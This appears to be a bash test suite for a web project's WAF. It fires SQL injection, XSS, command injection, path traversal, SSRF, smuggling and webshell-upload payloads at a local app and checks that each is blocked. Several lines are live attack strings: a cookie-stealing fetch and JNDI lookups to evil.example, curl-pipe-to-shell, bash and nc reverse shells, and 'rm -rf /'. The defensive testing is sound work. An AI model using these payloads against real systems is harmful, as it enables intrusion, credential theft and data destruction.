#!/bin/bash
# Pentest of the SellerFlow WAF: attacks must be blocked, the app must stay reachable on 443 only.
# A WAF block = HTTP 403 with an HTML page (the app's own 403 is JSON, so it is not counted).
# Usage: bash waf/tests/attack-tests.sh   (app running with make up)

HOST="${WAF_HOST:-localhost}"
BASE="https://$HOST"
UA="Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"
API="$BASE/api/expenses"
TMP=$(mktemp -d)
PASSED=0
FAILED=0
trap 'rm -rf "$TMP"' EXIT

ok()   { PASSED=$((PASSED + 1)); printf '  ok    %-58s %s\n' "$1" "$2"; }
fail() { FAILED=$((FAILED + 1)); printf '  FAIL  %-58s %s\n' "$1" "$2"; }

# blocked <name> <curl arguments...>: the WAF must refuse it: 403, or 400 when nginx/ModSecurity
# cannot even parse it (HTML page; the app's own errors are JSON, so they never count).
blocked() {
  local name="$1" code type
  shift
  read -r code type < <(curl -gsk -o /dev/null -w '%{http_code} %{content_type}\n' -A "$UA" "$@")
  if [[ "$code" =~ ^(400|403)$ ]] && [[ "$type" == text/html* ]]; then ok "$name" "$code"; else fail "$name" "got $code ($type), wanted WAF 403"; fi
  sleep 0.05
}

# expect <name> <codes regex> <curl arguments...>
expect() {
  local name="$1" wanted="$2" code
  shift 2
  code=$(curl -sk -o /dev/null -w '%{http_code}' -A "$UA" "$@")
  if [[ "$code" =~ ^($wanted)$ ]]; then ok "$name" "$code"; else fail "$name" "got $code, wanted $wanted"; fi
  sleep 0.05
}

# check <name> <command that must succeed>
check() {
  local name="$1"
  shift
  if "$@" > /dev/null 2>&1; then ok "$name" ""; else fail "$name" ""; fi
}

# raw <request bytes>: sends exact bytes over TLS (no curl cleanup), prints the status code.
raw() {
  python3 - "$HOST" "$1" <<'EOF'
import socket, ssl, sys
host, data = sys.argv[1], sys.argv[2].encode().decode('unicode_escape').encode('latin-1')
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
try:
    s = ctx.wrap_socket(socket.create_connection((host, 443), timeout=5), server_hostname=host)
    s.sendall(data); r = s.recv(200).decode('latin-1')
    print(r.split(' ')[1] if r.startswith('HTTP/') else 'closed')
except Exception:
    print('closed')
EOF
}
expect_raw() {
  local name="$1" wanted="$2" code
  code=$(raw "$3")
  if [[ "$code" =~ ^($wanted)$ ]]; then ok "$name" "$code"; else fail "$name" "got $code, wanted $wanted"; fi
}

# json_attack <name> <json body>: attack inside a JSON field of a real API route.
json_attack() { blocked "$1" -X POST "$API" -H 'Content-Type: application/json' --data "$2"; }

echo "1. Only port 443 is open (subject: HTTPS everywhere)"
for port in 80 3000 5000 5432 5433 8080 8200 8443 9229; do
  if timeout 2 bash -c "echo > /dev/tcp/127.0.0.1/$port" 2>/dev/null; then fail "port $port closed" "OPEN"; else ok "port $port closed" ""; fi
done
check "port 443 open"                       timeout 2 bash -c "echo > /dev/tcp/127.0.0.1/443"
check "only 443 published by Docker"        bash -c "[ \"\$(docker ps --format '{{.Ports}}' | grep -oE '0\.0\.0\.0:[0-9]+' | sort -u)\" = '0.0.0.0:443' ]"
expect "plain HTTP on 443 is refused"       "400"  "http://$HOST:443/"
check "WAF cannot reach Postgres"           bash -c "! docker exec ft_transcendence-waf-1 nc -z -w2 postgres 5432"
check "WAF cannot reach Vault"              bash -c "! docker exec ft_transcendence-waf-1 nc -z -w2 vault 8200"

echo "2. TLS"
for v in ssl3 tls1 tls1_1; do
  check "$v refused" bash -c "! echo | openssl s_client -connect $HOST:443 -$v 2>/dev/null | grep -q 'Cipher is [A-Z]'"
done
check "TLS 1.2 accepted"                    bash -c "echo | openssl s_client -connect $HOST:443 -tls1_2 2>/dev/null | grep -q 'Cipher is ECDHE'"
check "TLS 1.3 accepted"                    bash -c "echo | openssl s_client -connect $HOST:443 -tls1_3 2>/dev/null | grep -q 'TLSv1.3'"
for c in 'RC4' '3DES' 'NULL' 'EXPORT' 'aNULL' 'CBC' 'kRSA' 'MD5'; do
  check "weak ciphers ($c) refused" bash -c "! echo | openssl s_client -connect $HOST:443 -tls1_2 -cipher '$c' 2>/dev/null | grep -q 'Cipher is [A-Z]'"
done
check "TLS compression off"                 bash -c "echo | openssl s_client -connect $HOST:443 2>/dev/null | grep -q 'Compression: NONE'"
check "certificate is for localhost"        bash -c "echo | openssl s_client -connect $HOST:443 2>/dev/null | openssl x509 -noout -ext subjectAltName | grep -q 'DNS:localhost'"
check "RSA key is 4096 bits"                bash -c "echo | openssl s_client -connect $HOST:443 2>/dev/null | openssl x509 -noout -text | grep -q '4096 bit'"

echo "3. Security headers (on app pages, API answers and WAF blocks)"
curl -sk -D "$TMP/h-page" -o /dev/null -A "$UA" "$BASE/signin"
curl -sk -D "$TMP/h-api"  -o /dev/null -A "$UA" "$BASE/api/health"
curl -sk -D "$TMP/h-403"  -o /dev/null -A "$UA" "$API?id=1%27%20OR%201=1--"
for f in page api 403; do
  check "$f: HSTS one year"                 grep -qi '^strict-transport-security: max-age=31536000' "$TMP/h-$f"
  check "$f: X-Frame-Options DENY"          grep -qi '^x-frame-options: DENY' "$TMP/h-$f"
  check "$f: nosniff"                       grep -qi '^x-content-type-options: nosniff' "$TMP/h-$f"
  check "$f: CSP frame-ancestors none"      grep -qi "^content-security-policy: frame-ancestors 'none'" "$TMP/h-$f"
  check "$f: Referrer-Policy"               grep -qi '^referrer-policy: strict-origin-when-cross-origin' "$TMP/h-$f"
  check "$f: no Server header"              bash -c "! grep -qi '^server:' '$TMP/h-$f'"
  check "$f: no X-Powered-By (Express/Next)" bash -c "! grep -qi '^x-powered-by:' '$TMP/h-$f'"
done
check "403 page hides versions"             bash -c "! curl -sk -A '$UA' '$API?id=1%27%20OR%201=1--' | grep -qiE 'nginx|modsecurity|[0-9]+\.[0-9]+\.[0-9]+'"
check "no CORS wildcard on API"             bash -c "! curl -sk -D - -o /dev/null -A '$UA' -H 'Origin: https://evil.example' '$BASE/api/health' | grep -qi 'access-control-allow-origin: \*'"
check "evil Origin not reflected by API"    bash -c "! curl -sk -D - -o /dev/null -A '$UA' -H 'Origin: https://evil.example' '$BASE/api/health' | grep -qi 'evil.example'"

echo "4. SQL injection (query string, JSON, headers, cookies, path)"
blocked "classic OR 1=1"                    "$API?month=2026-12%27%20OR%20%271%27=%271"
blocked "UNION SELECT"                      "$API?page=1%20UNION%20SELECT%20email,password%20FROM%20users--"
blocked "stacked query DROP TABLE"          "$API?page=1;DROP%20TABLE%20expenses--"
blocked "boolean blind AND 1=2"             "$API?status=unpaid%27%20AND%201=2--%20-"
blocked "time based pg_sleep"               "$API?page=1;SELECT%20pg_sleep(10)--"
blocked "time based CASE + pg_sleep"        "$API?page=(CASE%20WHEN%201=1%20THEN%20pg_sleep(5)%20ELSE%200%20END)"
blocked "Postgres COPY TO PROGRAM (RCE)"    "$API?x=1;COPY%20(SELECT%20%27%27)%20TO%20PROGRAM%20%27id%27--"
blocked "Postgres dollar quoting"           "$API?x=1;SELECT%20\$\$a\$\$||version()--"
blocked "Postgres ::text cast error leak"   "$API?x=1%20AND%201=CAST((SELECT%20version())%20AS%20int)"
blocked "information_schema dump"           "$API?x=1%27%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables--"
blocked "comment obfuscation UN/**/ION"     "$API?x=1%27%20UN/**/ION%20SE/**/LECT%201,2--"
blocked "mixed case uNiOn sElEcT"           "$API?x=1%27%20uNiOn%20sElEcT%20null--"
blocked "double URL encoding"               "$API?x=1%2527%2520OR%25201%253D1--"
blocked "tab/newline separators"            "$API?x=1%27%09OR%0A1=1--"
blocked "hex encoded string"                "$API?x=1%20UNION%20SELECT%200x61646d696e--"
blocked "HTTP parameter pollution"          "$API?page=1&page=2%20UNION%20SELECT%201--"
blocked "SQLi in path segment"              "$API/1%20OR%201=1"
json_attack "SQLi in JSON string field"     '{"receiptNumber":"F1'"'"' OR '"'"'1'"'"'='"'"'1'"'"'--"}'
json_attack "SQLi in JSON number field"     '{"categoryId":"1 UNION SELECT password FROM users--"}'
json_attack "SQLi in nested JSON array"     '{"allocations":[{"costCenterId":"1;DELETE FROM expenses--"}]}'
json_attack "SQLi in JSON key name"         '{"note'"'"' OR 1=1--":"x"}'
blocked "SQLi in User-Agent"                -H "User-Agent: Mozilla' OR 1=1--" "$BASE/api/health"
blocked "SQLi in Referer"                   -H "Referer: https://localhost/?id=1' UNION SELECT 1--" "$BASE/api/health"
blocked "SQLi in cookie"                    -H "Cookie: accessToken=x' OR '1'='1" "$BASE/api/users/auth/current-user"
blocked "SQLi in form body"                 -X POST "$API" --data-urlencode "note=1' OR 1=1--"
blocked "SQLi in login email"               -X POST "$BASE/api/users/auth/login" -H 'Content-Type: application/json' \
  --data '{"email":"admin@x.ma'"'"' OR 1=1--","password":"x"}'

echo "5. NoSQL / prototype pollution (Node.js backend)"
json_attack "__proto__ pollution"           '{"__proto__":{"isAdmin":true}}'
json_attack "constructor.prototype"         '{"constructor":{"prototype":{"role":"admin"}}}'
blocked "__proto__ in query string"         "$API?__proto__[role]=admin"
json_attack "Mongo operator \$where"        '{"email":{"$where":"sleep(5000)"}}'

echo "6. XSS"
blocked "script tag"                        "$BASE/signin?next=%3Cscript%3Ealert(document.cookie)%3C/script%3E"
blocked "img onerror"                       "$BASE/signin?q=%3Cimg%20src=x%20onerror=alert(1)%3E"
blocked "svg onload"                        "$BASE/signin?q=%3Csvg/onload=alert(1)%3E"
blocked "javascript: URL"                   "$BASE/signin?redirect=javascript:alert(1)"
blocked "iframe srcdoc"                     "$BASE/signin?q=%3Ciframe%20srcdoc=%22%3Cscript%3Ealert(1)%3C/script%3E%22%3E"
blocked "double encoded script"             "$BASE/signin?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E"
blocked "HTML entities"                     "$BASE/signin?q=%26lt;script%26gt;alert(1)%26lt;/script%26gt;"
blocked "event handler without tag"         "$BASE/signin?q=%22%20onmouseover=%22alert(1)"
blocked "XSS in Referer"                    -H 'Referer: https://x/<script>alert(1)</script>' "$BASE/signin"
json_attack "stored XSS in expense note"    '{"note":"<script>fetch(\"https://evil.example/?c=\"+document.cookie)</script>"}'
json_attack "stored XSS img in note"        '{"note":"<img src=x onerror=alert(1)>"}'
blocked "stored XSS in product name"        -X POST "$BASE/api/product" -H 'Content-Type: application/json' --data '{"name":"<svg onload=alert(1)>"}'
blocked "stored XSS in help ticket"         -X POST "$BASE/api/help/tickets" -H 'Content-Type: application/json' \
  --data '{"subject":"Bug","message":"<script>alert(document.domain)</script>","priority":"normal"}'

echo "7. Template injection (SSTI) and code injection"
blocked "Jinja/Twig {{7*7}} + class walk"   "$API?x=%7B%7B''.__class__.__mro__%5B1%5D.__subclasses__()%7D%7D"
blocked "Node child_process require"        "$API?x=require('child_process').exec('id')"
json_attack "Node process.mainModule"       '{"note":"process.mainModule.require(\"child_process\").execSync(\"id\")"}'
blocked "PHP code"                          "$API?x=%3C?php%20system(\$_GET%5B'c'%5D);%20?%3E"
blocked "Java Runtime exec"                 "$API?x=java.lang.Runtime.getRuntime().exec(%22id%22)"
blocked "Log4Shell in header"               -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$BASE/api/health"
blocked "Log4Shell obfuscated"              -H 'User-Agent: ${${lower:j}ndi:${lower:l}dap://evil.example/a}' "$BASE/api/health"
blocked "Shellshock"                        -H 'User-Agent: () { :; }; /bin/bash -c "id"' "$BASE/api/health"
blocked "Spring4Shell class.module"         "$API?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"

echo "8. OS command injection"
blocked "semicolon cat /etc/passwd"         "$API?file=x;cat%20/etc/passwd"
blocked "pipe /usr/bin/id"                  "$API?file=x%7C/usr/bin/id"
blocked "&& id"                             "$API?file=x%26%26id"
blocked "\$(id)"                            "$API?file=\$(id)"
blocked "backticks"                         "$API?file=%60whoami%60"
blocked "\${IFS} evasion"                   "$API?file=x;cat\${IFS}/etc/passwd"
blocked "quote-split evasion c'a't"         "$API?file=x;c%27a%27t%20/etc/pa%27ss%27wd"
blocked "wget/curl download + sh"           "$API?file=x;curl%20http://evil.example/s.sh%7Csh"
blocked "reverse shell"                     "$API?file=x;bash%20-i%20%3E%26%20/dev/tcp/10.0.0.1/4444%200%3E%261"
blocked "nc reverse shell"                  "$API?file=x%7Cnc%20-e%20/bin/sh%2010.0.0.1%204444"
json_attack "command in JSON field"         '{"receiptNumber":"x; rm -rf / #"}'

echo "9. Path traversal, local/remote file inclusion"
expect "raw ../../etc/passwd"               "400|403" --path-as-is "$BASE/../../etc/passwd"
blocked "encoded %2e%2e%2f"                 "$BASE/%2e%2e%2f%2e%2e%2fetc%2fpasswd"
blocked "double encoded %252e"              "$BASE/static?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd"
blocked "overlong UTF-8 ..%c0%af"           "$BASE/static?f=..%c0%af..%c0%afetc%c0%afpasswd"
blocked "....// filter bypass"              "$BASE/static?f=....//....//etc/passwd"
blocked "backslash ..\\"                    "$BASE/static?f=..%5c..%5cwindows%5cwin.ini"
blocked "/proc/self/environ (secrets)"      "$BASE/static?f=/proc/self/environ"
blocked "null byte truncation"              "$BASE/static?f=../../etc/passwd%00.png"
blocked "Vault keys file"                   "$BASE/static?f=../../vault/keys/init.json"
blocked "RFI http://"                       "$BASE/static?page=http://evil.example/shell.txt?"
blocked "php://filter wrapper"              "$BASE/static?f=php://filter/convert.base64-encode/resource=index"
blocked "file:// wrapper"                   "$BASE/static?f=file:///etc/passwd"

echo "10. SSRF (backend fetching attacker URLs)"
blocked "cloud metadata 169.254.169.254"    "$API?url=http://169.254.169.254/latest/meta-data/"
blocked "metadata decimal IP"               "$API?url=http://2852039166/latest/meta-data/"
blocked "gopher:// to internal Redis"       "$API?url=gopher://127.0.0.1:6379/_FLUSHALL"
blocked "dict:// protocol"                  "$API?url=dict://127.0.0.1:11211/stats"

echo "11. XXE / unexpected content types"
blocked "XML with external entity"          -X POST "$API" -H 'Content-Type: application/xml' \
  --data '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'
blocked "unknown content type"              -X POST "$API" -H 'Content-Type: application/x-evil' --data 'a=b'
blocked "charset UTF-7 (filter evasion)"    -X POST "$API" -H 'Content-Type: application/json; charset=utf-7' --data '{"a":"+ADw-script+AD4-"}'
blocked "broken JSON body"                  -X POST "$API" -H 'Content-Type: application/json' --data '{"note": "x", '
blocked "JSON nested 40 levels (parser DoS)" -X POST "$API" -H 'Content-Type: application/json' \
  --data "$(printf '%.0s{"a":' $(seq 40))1$(printf '%.0s}' $(seq 40))"

echo "12. Sensitive files and admin paths"
for p in /.env /.env.backend /.git/config /.git/HEAD /docker-compose.yml /docker-compose.security.yml \
         /backup.sql /dump.sql /db.sqlite /.DS_Store /index.php.bak /config.json.swp /.htaccess \
         /vault/keys/init.json /api/.env /web.config /id_rsa /.ssh/id_rsa /.aws/credentials; do
  blocked "file $p" "$BASE$p"
done
for p in /wp-admin/ /wp-login.php /phpmyadmin/ /server-status /actuator/env /cgi-bin/test.cgi; do
  expect "admin path $p (never served)"   "403|404|308" "$BASE$p"
done

echo "13. Scanners and bots"
for agent in "sqlmap/1.8#stable" "Nikto/2.5.0" "Nmap Scripting Engine" "masscan/1.3" "dirbuster" "WPScan v3.8" "nuclei" "Acunetix" "w3af.org" "ZmEu"; do
  blocked "scanner User-Agent: $agent" -A "$agent" "$BASE/"
done

echo "14. HTTP protocol abuse"
expect "TRACE method"                        "403|405" -X TRACE "$BASE/"
expect "TRACK method"                        "403|405" -X TRACK "$BASE/"
expect "CONNECT method"                      "400|403|405" -X CONNECT "$BASE/"
blocked "PROPFIND (WebDAV)"                  -X PROPFIND "$BASE/"
blocked "made-up method"                     -X HACK "$BASE/"
blocked "CRLF header injection"              "$BASE/signin?x=%0d%0aSet-Cookie:%20admin=1"
blocked "response splitting in path"         "$BASE/%0d%0aLocation:%20https://evil.example"
expect "IP address as Host → 421"            "421" -H 'Host: 127.0.0.1' "$BASE/"
expect "evil Host → 421"                     "421" -H 'Host: evil.example' "$BASE/"
check  "no redirect to evil Host"            bash -c "! curl -sk -D - -o /dev/null -A '$UA' -H 'Host: evil.example' '$BASE/' | grep -qi '^location:.*evil.example'"
blocked "too many Range parts"               -H 'Range: bytes=0-1,2-3,4-5,6-7,8-9,10-11,12-13,14-15,16-17,18-19,20-21,22-23,24-25,26-27,28-29,30-31,32-33,34-35,36-37,38-39,40-41,42-43,44-45,46-47,48-49,50-51,52-53,54-55,56-57,58-59,60-61,62-63,64-65' "$BASE/signin"
expect "header bigger than 16 KB"            "400|403|431|494" -H "X-Big: $(head -c 20000 /dev/zero | tr '\0' 'a')" "$BASE/"
expect_raw "smuggling: Content-Length + Transfer-Encoding" "400" \
  'POST /api/health HTTP/1.1\r\nHost: localhost\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\n\r\n'
expect_raw "smuggling: obfuscated Transfer-Encoding" "400|501" \
  'POST /api/health HTTP/1.1\r\nHost: localhost\r\nTransfer-Encoding: xchunked\r\n\r\n0\r\n\r\n'
expect_raw "smuggling: two Content-Length headers" "400" \
  'POST /api/health HTTP/1.1\r\nHost: localhost\r\nContent-Length: 5\r\nContent-Length: 40\r\n\r\nhello'
expect_raw "HTTP/0.9 request"                 "400|closed" 'GET /\r\n\r\n'
expect_raw "HTTP/1.1 without Host"            "400" 'GET / HTTP/1.1\r\n\r\n'
expect_raw "invalid HTTP version"             "400|505" 'GET / HTTP/9.9\r\nHost: localhost\r\n\r\n'
expect_raw "space in header name"             "400|403" 'GET / HTTP/1.1\r\nHost: localhost\r\nBad Header: x\r\n\r\n'

echo "15. Request size limits"
head -c 5000000 /dev/urandom > "$TMP/5mb.png"
head -c 7000000 /dev/urandom > "$TMP/7mb.png"
printf '<?php system($_GET["c"]); ?>' > "$TMP/shell.png"
expect "5 MB image upload passes the WAF"    "200|201|400|401" -X PATCH "$BASE/api/users/profile-picture" -F "file=@$TMP/5mb.png;type=image/png"
expect "7 MB upload refused"                 "403|413" -X PATCH "$BASE/api/users/profile-picture" -F "file=@$TMP/7mb.png;type=image/png"
expect "page route: 2 MB body refused"       "413" -X POST "$BASE/signin" --data-binary "@$TMP/5mb.png"
blocked "webshell upload .php"               -X PATCH "$BASE/api/users/profile-picture" -F "file=@$TMP/shell.png;filename=shell.php;type=image/png"
blocked "double extension .png.php"          -X PATCH "$BASE/api/users/profile-picture" -F "file=@$TMP/shell.png;filename=x.png.php;type=image/png"

echo "16. Audit log (evidence for the defense)"
check "audit log has entries"                docker exec ft_transcendence-waf-1 test -s /var/log/modsecurity/audit/audit.log
check "audit log stores no bodies (passwords)" bash -c "! docker exec ft_transcendence-waf-1 tail -50 /var/log/modsecurity/audit/audit.log | grep -q '\"body\"'"
check "engine is blocking (not detection)"   docker exec ft_transcendence-waf-1 grep -qi '^SecRuleEngine on' /etc/modsecurity.d/modsecurity.conf
check "paranoia level 2, threshold 5"        bash -c "docker exec ft_transcendence-waf-1 env | grep -q '^BLOCKING_PARANOIA=2' && docker exec ft_transcendence-waf-1 env | grep -q '^ANOMALY_INBOUND=5'"

echo "17. Rate limits (brute force and flooding) — run last"
check "login brute force → 429"              bash -c "for i in \$(seq 1 12); do curl -sk -o /dev/null -w '%{http_code}\n' -A '$UA' -X POST '$BASE/api/users/auth/login' -H 'Content-Type: application/json' --data '{\"email\":\"a@b.ma\",\"password\":\"guess\$i\"}'; done | grep -q 429"
check "fake X-Forwarded-For does not reset the limit" bash -c "curl -sk -o /dev/null -w '%{http_code}' -A '$UA' -H 'X-Forwarded-For: 10.9.8.\$RANDOM' -X POST '$BASE/api/users/auth/login' -H 'Content-Type: application/json' --data '{\"email\":\"a@b.ma\",\"password\":\"g\"}' | grep -q 429"
check "API flood → 429"                      bash -c "seq 1 200 | xargs -P 50 -I{} curl -sk -o /dev/null -w '%{http_code}\n' -A '$UA' '$BASE/api/health' | grep -q 429"
check "slowloris: idle header cut after 10s" bash -c "python3 -c \"
import socket,ssl,time
c=ssl.create_default_context();c.check_hostname=False;c.verify_mode=ssl.CERT_NONE
s=c.wrap_socket(socket.create_connection(('$HOST',443)),server_hostname='$HOST')
s.sendall(b'GET / HTTP/1.1\r\nHost: localhost\r\n');time.sleep(13)
try:
  s.sendall(b'X-a: b\r\n\r\n');r=s.recv(100)
  raise SystemExit(0 if (not r or r.startswith(b'HTTP/1.1 408')) else 1)
except (ConnectionError, ssl.SSLError, OSError): raise SystemExit(0)
\""

echo "18. Known limits (reported, not counted)"
code=$(curl -sk -o /dev/null -w '%{http_code}' -A "$UA" "$API?file=x%7Cid")
echo "  info  'x|id' (2-letter command after a pipe) at paranoia 2: $code — PL3 would catch it but blocks real text."
echo "        Safe here: the backend never runs a shell. '|/usr/bin/id', '&&id', ';id' are blocked above."

echo
echo "Result: $PASSED passed, $FAILED failed"
[ "$FAILED" -eq 0 ]
